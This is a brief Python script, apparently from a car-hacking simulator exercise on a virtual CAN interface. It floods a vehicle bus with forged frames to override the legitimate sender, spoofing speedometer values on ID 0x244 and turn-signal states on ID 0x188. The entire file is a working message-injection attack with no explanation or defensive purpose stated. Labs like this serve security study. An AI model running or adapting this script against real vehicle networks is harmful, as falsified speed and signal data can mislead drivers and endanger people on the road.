import can
import time

bus = can.interface.Bus(channel='vcan0', interface='socketcan')

def flood(can_id, data_hex, duration=3, interval=0.01):
    """Repeatedly send a frame to override the legitimate sender."""
    data = bytes.fromhex(data_hex)
    msg = can.Message(arbitration_id=can_id, data=data, is_extended_id=False)
    end_time = time.time() + duration
    while time.time() < end_time:
        bus.send(msg)
        time.sleep(interval)

if __name__ == "__main__":
    print("Flooding speed to max...")
    flood(0x244, "0000003894", duration=3)

    print("Resetting speed to zero...")
    flood(0x244, "0000000000", duration=2)

    print("Left turn signal ON for 3s...")
    flood(0x188, "01", duration=3)
    print("Turn signal OFF...")
    flood(0x188, "00", duration=1)

    time.sleep(1)

    print("Right turn signal ON for 3s...")
    flood(0x188, "02", duration=3)
    print("Turn signal OFF...")
    flood(0x188, "00", duration=1)

    print("Replay sequence complete.")
